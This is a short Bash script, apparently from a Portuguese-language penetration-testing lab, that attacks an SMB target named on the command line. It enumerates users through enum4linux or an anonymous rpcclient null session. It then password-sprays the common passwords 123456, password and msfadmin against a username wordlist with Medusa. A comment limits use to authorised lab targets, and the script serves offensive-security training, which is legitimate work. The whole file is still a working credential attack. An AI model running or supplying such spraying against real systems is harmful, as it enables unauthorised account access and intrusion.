#!/usr/bin/env bash
#
# smb_bruteforce.sh
# Cenario 3 - Enumeracao de usuarios + password spraying em SMB com Medusa
#
# Uso: ./smb_bruteforce.sh <IP_ALVO>
# Exemplo: ./smb_bruteforce.sh 192.168.56.102
#
# Requer: enum4linux (ou rpcclient) e medusa instalados no Kali Linux
# ATENCAO: use apenas contra alvos proprios/autorizados (laboratorio isolado).

set -euo pipefail

TARGET="${1:?Informe o IP do alvo. Ex: ./smb_bruteforce.sh 192.168.56.102}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORDLISTS_DIR="$SCRIPT_DIR/../wordlists"

echo "[*] Alvo: $TARGET"
echo "[*] Etapa 1 - Enumerando usuarios via SMB (enum4linux)..."
if command -v enum4linux >/dev/null 2>&1; then
  enum4linux -U "$TARGET"
else
  echo "[!] enum4linux nao encontrado, tentando rpcclient..."
  rpcclient -U "" -N "$TARGET" -c "enumdomusers"
fi

echo
echo "[*] Etapa 2 - Password spraying: poucas senhas comuns x lista de usuarios"
for senha in 123456 password msfadmin; do
  echo ">> Testando senha: $senha"
  medusa -h "$TARGET" -U "$WORDLISTS_DIR/usernames.txt" -p "$senha" -M smbnt
done
